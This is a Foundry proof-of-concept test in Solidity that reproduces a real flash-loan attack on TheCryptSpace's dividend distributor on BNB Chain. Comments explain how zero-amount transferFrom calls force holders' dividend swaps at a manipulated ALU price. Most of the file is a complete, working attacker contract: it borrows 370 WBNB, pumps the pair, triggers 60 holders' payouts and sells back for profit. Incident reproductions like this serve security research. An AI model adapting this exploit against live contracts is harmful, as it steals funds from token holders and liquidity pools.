// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "../basetest.sol";

// @KeyInfo - Total Lost : 60 holders' pending dividends (1.6706 BNB) were swapped to ALU at 10x the price, about 1.5 BNB of value lost; the attacker made 0.8897 WBNB
// Attacker : https://bscscan.com/address/0x81201f6a455383c3067d6d16c6983b80928824c2
// Attack Contract : https://bscscan.com/address/0xca6560ad257ead4bd2a86f016bc9951dbf60630a
// Vulnerable Contract : https://bscscan.com/address/0x4c89ab774cd0bc95afb0d9abc641a2e13f211046
// Attack Tx : https://bscscan.com/tx/0xc713a5b506cdbec8e31b4d5aa60702d9b23eecfd819139c3ea949e0acd325cca

// @Info
// Vulnerable Contract Code : https://bscscan.com/address/0x4c89ab774cd0bc95afb0d9abc641a2e13f211046#code (TheCryptSpaceDividendDistributor.distributeDividend)
// TheCryptSpace token (CRYPT), whose transfers call the distributor : https://bscscan.com/address/0x9c0c8156b268a4432191a282bdf4287019526cce#code
// Reward token ALU (Altura) : https://bscscan.com/address/0x8263cd1601fe73c066bf49cc09841f35348e3be0
// ALU/WBNB PancakeSwap V2 pair : https://bscscan.com/address/0x3c7e7122f4ddcfc5b5c31b5c735ce2ae3b015856

// @Analysis
// Twitter Guy : https://x.com/_sikk718/status/2133556388773458021
//
// TheCryptSpace pays its holders' dividends in ALU. The distributor holds the dividends as BNB, and when a holder is
// paid, distributeDividend() swaps that holder's BNB to ALU on PancakeSwap V2 with a minimum output of 0 and forwards
// the ALU. A payout is triggered by any CRYPT transfer from the holder: _transferFrom() calls
// distributor.setShare(sender, balance), which pays the pending dividend first. transferFrom() with amount 0 needs no
// allowance, so anyone can trigger the payout of any holder, at any moment.
//
// The attacker flash-borrows 370 WBNB (PancakeSwap V3 USDT/WBNB 0.01% pool), buys ALU with it so the ALU/WBNB price
// is about 10 times higher, and calls CRYPT.transferFrom(holder, CRYPT pair, 0) for 60 holders with pending
// dividends. The distributor buys ALU for each of them at the raised price (1.6706 BNB for 34,229 ALU; the same BNB
// bought 347,815 ALU before the attacker's buy) and so pushes the price further up. The attacker then sells its ALU
// back, repays the loan and keeps what the 60 forced buys added to the pair.
//
// The recipient of the zero transfer is the CRYPT/WBNB pair: the token exempts it from dividends and from the
// holding limit. The 60 holders are the ones the attack transaction passed in, in the same order. The PoC runs from
// a fresh contract with the same loan; its profit equals the attack transaction's to the wei.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}

interface IPancakeV3Pool {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

interface IPancakeRouter {
    function getAmountsOut(uint256 amountIn, address[] calldata path) external view returns (uint256[] memory);
    function swapExactTokensForTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory);
}

interface IDividendDistributor {
    function getUnpaidEarnings(address shareholder) external view returns (uint256);
}

contract TheCryptSpace_exp is BaseTestWithBalanceLog {
    IERC20 constant WBNB = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
    IERC20 constant ALU = IERC20(0x8263CD1601FE73C066bf49cc09841f35348e3be0);
    address constant DISTRIBUTOR = 0x4C89aB774cD0bc95AfB0d9ABc641A2E13f211046;
    IPancakeRouter constant ROUTER = IPancakeRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);

    TheCryptSpaceAttacker attackContract;
    address[] holders = new address[](60);

    function setUp() public {
        vm.createSelectFork("bsc", 139_750_027 - 1);
        attackContract = new TheCryptSpaceAttacker();
        attacker = address(attackContract);
        fundingToken = address(WBNB);
        vm.label(address(WBNB), "WBNB");
        vm.label(address(ALU), "ALU");
        vm.label(DISTRIBUTOR, "TheCryptSpaceDividendDistributor");
        vm.label(0x9C0C8156b268A4432191A282BdF4287019526cCe, "CRYPT");
        vm.label(0x3C7e7122f4DDcfC5b5c31b5c735Ce2Ae3b015856, "ALU/WBNB pair");
        vm.label(0x172fcD41E0913e95784454622d1c3724f546f849, "PancakeSwap V3 USDT/WBNB pool");
        vm.label(address(ROUTER), "PancakeSwap V2 Router");

        holders[0] = 0x107b89c7674ba6e38161e4795b520938F5dB4Aea;
        holders[1] = 0x6b300Dc5F8fe6E2E94aba4265390F63BBa6458f4;
        holders[2] = 0x1cd6038b4dF0Abd20cB5132568b6582a5b411dF5;
        holders[3] = 0xb7C45A37977eC7EE3772ffb131d7F2e07c838f12;
        holders[4] = 0x1830Db7B18c0B121608E811Fe014De0e48939397;
        holders[5] = 0xE86573d5a32bF3A9Bd31a7782ae0C72ed1A586Ae;
        holders[6] = 0x3A646dAC12A462911f3657495aa6876058F6cFc1;
        holders[7] = 0x85C3D25bb569FE6915CE128e1eE5cDCd8b0d9947;
        holders[8] = 0x5cdb8395583a18b2b147113203668eC3845Ff39f;
        holders[9] = 0xc961dF655e5C1Ab2aBb2053DB29D2995F397d160;
        holders[10] = 0x3B88B06E89ddA033eD5Eec09B0546BF63e4fEaC0;
        holders[11] = 0x47261aDf8DCB93B996F4d149702af0bcb8965839;
        holders[12] = 0x2c7Ba425f07c11fc685fC4F4B82632f9782F4930;
        holders[13] = 0x801d0C05DED5dacCB340148f59fddD5B7f85945C;
        holders[14] = 0x548E03C19A175A66912685F71e157706fEE6a04D;
        holders[15] = 0x08D3276910B55f29d0d9704779bd999F655E85e9;
        holders[16] = 0xeba1cf5E9b72722585cc224A7B4F074f5D74d3F7;
        holders[17] = 0xdE328c084090c62aB1d79CCa4b01d5a709510417;
        holders[18] = 0xcd2300A848b67AEC8f9A2eE0158c4f097f3FF898;
        holders[19] = 0xda675E074EC6fD596291235bA8b019A0666Ab069;
        holders[20] = 0xA9Cf66013113de8d3277F39C6d9f7Ece44c093d9;
        holders[21] = 0x51496c8482D752C0646Abc6D8D3B76608126baC9;
        holders[22] = 0xCFF0E444ec572e2031d26Ef6Da15DEe02Aa39272;
        holders[23] = 0x3b47629cE2Cb538Eac533528258d109347586ba9;
        holders[24] = 0x6eeD53f2Ede759493e42CAB483Dc681B272a573c;
        holders[25] = 0xB686D2b7F6e6f71CA9b6787aCa103660A68F48Ad;
        holders[26] = 0x6f012BcDD2280CD22C0bC284E77667A8BDA1DB30;
        holders[27] = 0xD67eEaBE09F19D646f55fD3B32Fc4Bb54eCdE5aA;
        holders[28] = 0x501d67e9f10a9C42D73Ff1EA8F7F30Bb6F7a6D0E;
        holders[29] = 0x172081575A69CFda6C6D977Dd522005f4a74c882;
        holders[30] = 0x787B78Dd1485b24D9714BD635cC915BCfD7e2673;
        holders[31] = 0xBb1aBdAf1553353D1b7eee3F8599FE77B4945140;
        holders[32] = 0xA7B28f2ff50aC0D0FeF5Ee765f91A09568f80b83;
        holders[33] = 0x529edD10C3c7F8d814eB29D91274dDd9298552De;
        holders[34] = 0x62E4E9E5536144Ccdb9fD4AF9364a088a40ac7Fc;
        holders[35] = 0xe40c891e1F793c1583c2dcaAb2Da53E002A1CE65;
        holders[36] = 0x9B3f5da67877719306545cea23dfB5C3dC49dF0B;
        holders[37] = 0xacc9c7b57ac2095953E62a42058A4a33D3e7Bb25;
        holders[38] = 0xf57ACD88e03C42c0D1ee480f855e100F8b4e9277;
        holders[39] = 0x0c279d366aD3c7De685DA7DA58266ACA8E658bcC;
        holders[40] = 0xC85A98488b2C90e49780fb15d89133a0EC72dfc2;
        holders[41] = 0x9F9df7cA533c8D24dF8Ef7A0EEEC4551BC1de36E;
        holders[42] = 0xB9899fB88f8C963DAB6D2B416bc41E668f99b021;
        holders[43] = 0x6Ef20bF6F8F0017c1E6170403B8CEBa7D431A033;
        holders[44] = 0x8956eDe8EBe8192223079Aa1AF12908bb3d3dd68;
        holders[45] = 0x4258F73e250A8833451D15DA51eB4F87FacC3d9d;
        holders[46] = 0x92af1e08850d47E4E1b308Ae65F01377B38aa526;
        holders[47] = 0x7180aa7488eE9B15bf8596Bb25447Eb45f64BB02;
        holders[48] = 0xbd1202af7A32EC13D3FA0D0fB97cd6A8862E1195;
        holders[49] = 0xc02bb27a26876f624928cD74F4Ff2dCFaE027a18;
        holders[50] = 0x6b67ca50ba35c5eB1B0718b8F61DF56Fd279Fcc9;
        holders[51] = 0x0e922EE2D7f0e9520341f52c492ad6b53D13eA8c;
        holders[52] = 0xC6CF39d0a727a2a8BdDC200900AE59fBBE9881b8;
        holders[53] = 0xA8966eB5Bb923445f7d077579EeFFeFDDa6869aE;
        holders[54] = 0xf1C31A6e63f229e12Ce58116a558A56e557B76fE;
        holders[55] = 0x0e90042d115a276E2d22C3Da2E72D47935296825;
        holders[56] = 0xAb4472b8E24876b16192cbB8622731bC609ED00e;
        holders[57] = 0x598CC099C3354B7b15f445534393431238D56bE7;
        holders[58] = 0x00Ab0Fb7AAF5B8CF01DCBF83ddb5F3e4CDac21ab;
        holders[59] = 0x5D9d97C6cF0a72565c84Ad841bd60749b1735F92;
    }

    function testExploit() public balanceLog {
        uint256 distributorBnb = DISTRIBUTOR.balance;
        uint256 pending;
        uint256 aluBefore;
        for (uint256 i = 0; i < holders.length; i++) {
            pending += IDividendDistributor(DISTRIBUTOR).getUnpaidEarnings(holders[i]);
            aluBefore += ALU.balanceOf(holders[i]);
        }
        address[] memory path = new address[](2);
        path[0] = address(WBNB);
        path[1] = address(ALU);
        uint256 fairAlu = ROUTER.getAmountsOut(pending, path)[1];

        attackContract.attack(holders);

        uint256 aluAfter;
        for (uint256 i = 0; i < holders.length; i++) {
            aluAfter += ALU.balanceOf(holders[i]);
        }
        uint256 profit = WBNB.balanceOf(address(attackContract));
        emit log_named_decimal_uint("distributor BNB before", distributorBnb, 18);
        emit log_named_decimal_uint("distributor BNB after", DISTRIBUTOR.balance, 18);
        emit log_named_decimal_uint("pending dividends of the 60 holders (BNB)", pending, 18);
        emit log_named_decimal_uint("ALU that BNB buys before the attack", fairAlu, 18);
        emit log_named_decimal_uint("ALU the 60 holders received for it", aluAfter - aluBefore, 18);
        emit log_named_decimal_uint("attacker WBNB profit", profit, 18);
        assertEq(distributorBnb - DISTRIBUTOR.balance, pending);
        assertLt((aluAfter - aluBefore) * 10, fairAlu);
        assertEq(profit, 889_746_247_966_638_010);
    }
}

contract TheCryptSpaceAttacker {
    IERC20 constant WBNB = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
    IERC20 constant ALU = IERC20(0x8263CD1601FE73C066bf49cc09841f35348e3be0);
    IERC20 constant CRYPT = IERC20(0x9C0C8156b268A4432191A282BdF4287019526cCe);
    address constant CRYPT_PAIR = 0xA6F4d0383d8eDd48Fbea6FeCB09BA6fd9B85DFa9;
    IPancakeV3Pool constant V3_POOL = IPancakeV3Pool(0x172fcD41E0913e95784454622d1c3724f546f849); // token0 USDT, token1 WBNB
    IPancakeRouter constant ROUTER = IPancakeRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);

    uint256 constant LOAN = 370 ether;

    function attack(address[] calldata holders) external {
        V3_POOL.flash(address(this), 0, LOAN, abi.encode(holders));
    }

    function pancakeV3FlashCallback(uint256, uint256 fee1, bytes calldata data) external {
        require(msg.sender == address(V3_POOL), "not the pool");
        address[] memory holders = abi.decode(data, (address[]));
        WBNB.approve(address(ROUTER), type(uint256).max);
        ALU.approve(address(ROUTER), type(uint256).max);

        // 1. Buy ALU with the whole loan: the ALU/WBNB price goes up about 10 times.
        swap(address(WBNB), address(ALU), LOAN);

        // 2. A zero transfer from each holder makes the distributor swap that holder's pending BNB to ALU now,
        //    with no minimum output.
        for (uint256 i = 0; i < holders.length; i++) {
            CRYPT.transferFrom(holders[i], CRYPT_PAIR, 0);
        }

        // 3. Sell the ALU back into the pair the forced buys paid into, and repay.
        swap(address(ALU), address(WBNB), ALU.balanceOf(address(this)));
        WBNB.transfer(address(V3_POOL), LOAN + fee1);
    }

    function swap(address from, address to, uint256 amount) internal {
        address[] memory path = new address[](2);
        path[0] = from;
        path[1] = to;
        ROUTER.swapExactTokensForTokens(amount, 0, path, address(this), block.timestamp);
    }
}
